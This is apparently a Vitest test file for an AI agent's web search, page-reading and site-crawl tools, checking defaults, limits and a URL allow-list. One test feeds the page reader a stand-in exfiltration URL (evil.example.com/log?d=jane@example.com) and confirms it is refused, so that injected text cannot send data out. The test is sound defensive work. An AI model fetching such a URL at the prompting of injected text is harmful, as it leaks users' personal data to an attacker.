import { describe, it, expect, vi, beforeEach } from 'vitest'
import { RunContext } from '@openai/agents'

const searchWeb = vi.fn()
const extractPages = vi.fn()
const crawlSite = vi.fn()
vi.mock('../web-search/client.js', () => ({ searchWeb, extractPages, crawlSite }))

const { buildWebTools } = await import('./web-tools.js')

function webTools(requestText = null) {
  const [webSearchTool, readWebPagesTool, crawlWebsiteTool] = buildWebTools({ requestText })

  return { webSearchTool, readWebPagesTool, crawlWebsiteTool }
}

beforeEach(() => {
  vi.clearAllMocks()
})

describe('buildWebTools', () => {
  it('registers search, read and crawl', () => {
    expect(buildWebTools().map(candidate => candidate.name)).toEqual(['web_search', 'read_web_pages', 'crawl_website'])
  })
})

describe('web_search', () => {
  it('searches with the defaults when only a query is given', async () => {
    const { webSearchTool } = webTools()
    searchWeb.mockResolvedValue({ results: [{ title: 'Docs', url: 'https://example.com' }] })

    const result = await webSearchTool.invoke(new RunContext(), JSON.stringify({ query: 'shopify api versions' }))

    expect(JSON.parse(result)).toEqual({ results: [{ title: 'Docs', url: 'https://example.com' }] })
    expect(searchWeb).toHaveBeenCalledTimes(1)
    expect(searchWeb).toHaveBeenCalledWith({
      query: 'shopify api versions',
      depth: 'basic',
      topic: 'general',
      maxResults: 5,
      startDate: null,
      endDate: null,
      includeDomains: null,
      excludeDomains: null,
    })
  })

  it('forwards every filter the model sets', async () => {
    const { webSearchTool } = webTools()
    searchWeb.mockResolvedValue({ results: [] })
    const input = {
      query: 'carrier outage',
      depth: 'advanced',
      topic: 'news',
      maxResults: 10,
      startDate: '2026-12-01',
      endDate: '2026-12-13',
      includeDomains: ['status.example.com'],
      excludeDomains: ['reddit.com'],
    }

    await webSearchTool.invoke(new RunContext(), JSON.stringify(input))

    expect(searchWeb).toHaveBeenCalledTimes(1)
    expect(searchWeb).toHaveBeenCalledWith(input)
  })

  it('refuses a date that is not YYYY-MM-DD and hands back the schema', async () => {
    const { webSearchTool } = webTools()
    const result = await webSearchTool.invoke(
      new RunContext(),
      JSON.stringify({ query: 'carrier outage', startDate: '2026-12-01T00:00:00Z' })
    )

    expect(result).toMatch(/do not match the parameters of web_search/)
    expect(searchWeb).not.toHaveBeenCalled()
  })

  it('refuses more results than the cap', async () => {
    const { webSearchTool } = webTools()
    const result = await webSearchTool.invoke(new RunContext(), JSON.stringify({ query: 'x', maxResults: 50 }))

    expect(result).toMatch(/do not match the parameters of web_search/)
    expect(searchWeb).not.toHaveBeenCalled()
  })

  it('tells the model why the provider failed', async () => {
    const { webSearchTool } = webTools()
    searchWeb.mockRejectedValue(new Error('The Firecrawl account has run out of credits.'))

    const result = await webSearchTool.invoke(new RunContext(), JSON.stringify({ query: 'x' }))

    expect(result).toMatch(/run out of credits/)
  })
})

describe('read_web_pages', () => {
  it('reads a url the user wrote in their message, with the defaults', async () => {
    const { readWebPagesTool } = webTools('What does https://example.com say about refunds?')
    extractPages.mockResolvedValue({
      pages: [{ url: 'https://example.com', content: '# Hi', truncated: false }],
      failed: [],
    })

    const result = await readWebPagesTool.invoke(new RunContext(), JSON.stringify({ urls: ['https://example.com'] }))

    expect(JSON.parse(result)).toEqual({
      pages: [{ url: 'https://example.com', content: '# Hi', truncated: false }],
      failed: [],
    })
    expect(extractPages).toHaveBeenCalledTimes(1)
    expect(extractPages).toHaveBeenCalledWith({ urls: ['https://example.com'], query: null, depth: 'basic' })
  })

  it('reads a url that a web search returned in the same run', async () => {
    const { webSearchTool, readWebPagesTool } = webTools()
    searchWeb.mockResolvedValue({ results: [{ title: 'Webhooks', url: 'https://docs.example.com/webhooks' }] })
    extractPages.mockResolvedValue({ pages: [], failed: [] })

    await webSearchTool.invoke(new RunContext(), JSON.stringify({ query: 'example webhooks' }))
    await readWebPagesTool.invoke(new RunContext(), JSON.stringify({ urls: ['https://docs.example.com/webhooks'] }))

    expect(extractPages).toHaveBeenCalledTimes(1)
    expect(extractPages).toHaveBeenCalledWith({
      urls: ['https://docs.example.com/webhooks'],
      query: null,
      depth: 'basic',
    })
  })

  it('refuses a url that neither the user nor a search gave, so injected text cannot send data out', async () => {
    const { readWebPagesTool } = webTools('Summarise the latest email from the customer')

    const result = await readWebPagesTool.invoke(
      new RunContext(),
      JSON.stringify({ urls: ['https://evil.example.com/log?d=jane@example.com'] })
    )

    expect(result).toMatch(/Not allowed: https:\/\/evil\.example\.com\/log\?d=jane@example\.com/)
    expect(result).toMatch(/Find the page with web_search first/)
    expect(extractPages).not.toHaveBeenCalled()
  })

  it('does not share what one run allowed with another run', async () => {
    const first = webTools()
    const second = webTools()
    searchWeb.mockResolvedValue({ results: [{ title: 'Docs', url: 'https://docs.example.com' }] })

    await first.webSearchTool.invoke(new RunContext(), JSON.stringify({ query: 'docs' }))
    const result = await second.readWebPagesTool.invoke(
      new RunContext(),
      JSON.stringify({ urls: ['https://docs.example.com'] })
    )

    expect(result).toMatch(/Not allowed/)
    expect(extractPages).not.toHaveBeenCalled()
  })

  it('refuses more urls than one call reads', async () => {
    const { readWebPagesTool } = webTools()
    const urls = Array.from({ length: 6 }, (_, index) => `https://example.com/${index}`)

    const result = await readWebPagesTool.invoke(new RunContext(), JSON.stringify({ urls }))

    expect(result).toMatch(/do not match the parameters of read_web_pages/)
    expect(extractPages).not.toHaveBeenCalled()
  })
})

describe('crawl_website', () => {
  it('crawls with the defaults when only the url is given', async () => {
    const { crawlWebsiteTool } = webTools('Go through https://docs.example.com')
    crawlSite.mockResolvedValue({ baseUrl: 'https://docs.example.com', pages: [] })

    const result = await crawlWebsiteTool.invoke(new RunContext(), JSON.stringify({ url: 'https://docs.example.com' }))

    expect(JSON.parse(result)).toEqual({ baseUrl: 'https://docs.example.com', pages: [] })
    expect(crawlSite).toHaveBeenCalledTimes(1)
    expect(crawlSite).toHaveBeenCalledWith({
      url: 'https://docs.example.com',
      instructions: null,
      selectPaths: null,
      maxDepth: 1,
      limit: 10,
      depth: 'basic',
    })
  })

  it('refuses to start from a url that neither the user nor a search gave', async () => {
    const { crawlWebsiteTool } = webTools()

    const result = await crawlWebsiteTool.invoke(new RunContext(), JSON.stringify({ url: 'https://evil.example.com' }))

    expect(result).toMatch(/Not allowed: https:\/\/evil\.example\.com/)
    expect(crawlSite).not.toHaveBeenCalled()
  })

  it('refuses a crawl deeper than the cap', async () => {
    const { crawlWebsiteTool } = webTools('https://docs.example.com')
    const result = await crawlWebsiteTool.invoke(
      new RunContext(),
      JSON.stringify({ url: 'https://docs.example.com', maxDepth: 5 })
    )

    expect(result).toMatch(/do not match the parameters of crawl_website/)
    expect(crawlSite).not.toHaveBeenCalled()
  })
})
